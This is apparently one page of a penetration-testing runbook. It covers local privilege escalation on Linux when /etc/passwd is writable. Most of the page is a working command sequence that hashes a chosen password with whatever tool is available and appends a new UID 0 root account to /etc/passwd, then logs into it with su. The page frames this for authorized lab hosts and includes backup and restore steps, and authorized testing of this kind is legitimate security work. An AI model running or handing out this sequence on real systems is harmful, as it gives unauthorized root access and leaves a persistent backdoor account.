# LPRIV-19. Writable `/etc/passwd`

**Run this when:** `/etc/passwd` is writable by the current user on an authorized, recoverable lab host.

## Confirm the writable account file

Writable check, backup:

```bash
ls -l /etc/passwd
cp --preserve=all -- /etc/passwd /tmp/passwd.bak
sha256sum -- /etc/passwd /tmp/passwd.bak
command -v openssl python3 python2 perl
```

**Look for:** owner write on the file, and any one hash tool in the list. The
account is added to `/etc/passwd` only; `/etc/shadow` stays untouched, so the
hash lives in that second field. Field 2 accepts any crypt(3) hash the box's
glibc understands, not one fixed algorithm.

## Append one recoverable account

**If found:** use this branch only after [LPRIV-14](./lpriv-14) verifies exact bytes, restore rights, an unused account name, and an out-of-band recovery option. The commands below require a fresh lab password and name chosen for this host; do not paste the placeholders unchanged.

Password, hash, append:

```bash
PW='<FRESH_LAB_PASSWORD>'; NAME='<FRESH_LAB_ACCOUNT>'
while getent passwd "$NAME" >/dev/null; do NAME="${NAME}0"; done

HASH=$( { openssl passwd -6 "$PW"; python3 -c 'import crypt,sys; print(crypt.crypt(sys.argv[1], crypt.mksalt(crypt.METHOD_SHA512)))' "$PW"; python2 -c 'import crypt,sys; print crypt.crypt(sys.argv[1], "$6$test$")' "$PW"; perl -e 'print crypt($ARGV[0], q($1$test$))' "$PW"; openssl passwd -1 "$PW"; } 2>/dev/null | grep '^\$' | head -n1 )
[ -n "$HASH" ] || HASH=$(openssl passwd -crypt "$PW")

printf '%s:%s:0:0:root:/root:%s\n' "$NAME" "$HASH" "$(command -v bash || command -v sh || echo /bin/sh)" >> /etc/passwd
getent passwd "$NAME"
su - "$NAME"
```

Every tool runs; `grep '^\$'` drops the usage text and missing binaries, so the
first real hash wins. Only OpenSSL older than 1.0 produces none, and it falls to
`-crypt`, which truncates to eight characters.

`su -` starts a login under the new account. Run `id` to confirm the expected
numeric identity; the prompt and home directory do not prove it.

`su` prompts for the password you set; it is not passwordless. Remove the line
afterwards, or restore the copy when the file must stay byte-exact. A second UID
0 account is a real login, not a modified user.

## Next by result

| Result | Next |
| --- | --- |
| File is writable and recovery prerequisites are satisfied | [LPRIV-14](./lpriv-14) before the change; a verified new identity goes to [LPRIV-15](./lpriv-15). |
| No restore rights, concurrent account manager, or untested recovery | Stop this branch and return to [LPRIV-06](./lpriv-06) for another observed path. |
| Account lookup or identity check fails after a change | Use the prepared recovery at [LPRIV-14](./lpriv-14); do not append another account. |


